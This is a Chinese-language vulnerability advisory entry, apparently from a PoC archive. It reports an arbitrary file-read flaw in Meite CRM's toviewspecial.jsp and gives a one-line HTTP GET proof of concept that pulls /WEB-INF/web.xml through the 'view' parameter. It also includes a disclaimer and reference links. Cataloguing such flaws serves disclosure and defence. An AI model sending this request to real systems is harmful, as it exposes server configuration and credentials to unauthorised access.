---
title: 美特 CRM /business/common/toviewspecial.jsp 文件读取漏洞
cve: ''
severity: 高危
type: 文件读取
vendor: 美特
product: 美特CRM
published: '2026-03-09'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/dg98Ll_Drh0d-JU7W8PnARquq9s17rd-1i8N4ONQ_w98K-QjMr81gU6hC_OQKEA5JoNpM01YA6x8Hg1MtsPqXIc-15KMlB1v9TNqIT4_3KsvhZdtRrobIu8nTw
references:
- https://cn-sec.com/archives/5179771.html
- https://zone.ci/e/tags/?tagname=%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E
- https://www.ihonker.com/thread-33380-1-1.html
- https://mrxn.net/tag/%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96
- https://github.com/1424306324
- https://www.ddpoc.com/DVB-2024-8418.html
- https://cn-sec.com/archives/tag/%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E
---

# 美特 CRM /business/common/toviewspecial.jsp 文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/dg98Ll_Drh0d-JU7W8PnARquq9s17rd-1i8N4ONQ_w98K-QjMr81gU6hC_OQKEA5JoNpM01YA6x8Hg1MtsPqXIc-15KMlB1v9TNqIT4_3KsvhZdtRrobIu8nTw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取
- **影响产品**：美特CRM
- **收录日期**：2026-03-09
- **PoC 状态**：Public

## 描述

美特CRM系统 toviewspecial.jsp 存在任意文件读取漏洞，攻击者可通过构造恶意请求绕过安全限制，直接读取服务器上的敏感文件（如配置文件、数据库凭证、日志文件等），导致系统信息泄露和进一步安全风险。

## PoC

```http
GET /business/common/toviewspecial.jsp?view=/WEB-INF/web.xml HTTP/1.1
```

独立文件：[`pocs/2026/2026_美特-crm-business-common-toviewspecial-jsp-文件读取漏洞.http`](../../pocs/2026/2026_美特-crm-business-common-toviewspecial-jsp-文件读取漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://cn-sec.com/archives/5179771.html
- https://zone.ci/e/tags/?tagname=%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E
- https://www.ihonker.com/thread-33380-1-1.html
- https://mrxn.net/tag/%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96
- https://github.com/1424306324
- https://www.ddpoc.com/DVB-2024-8418.html
- https://cn-sec.com/archives/tag/%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E
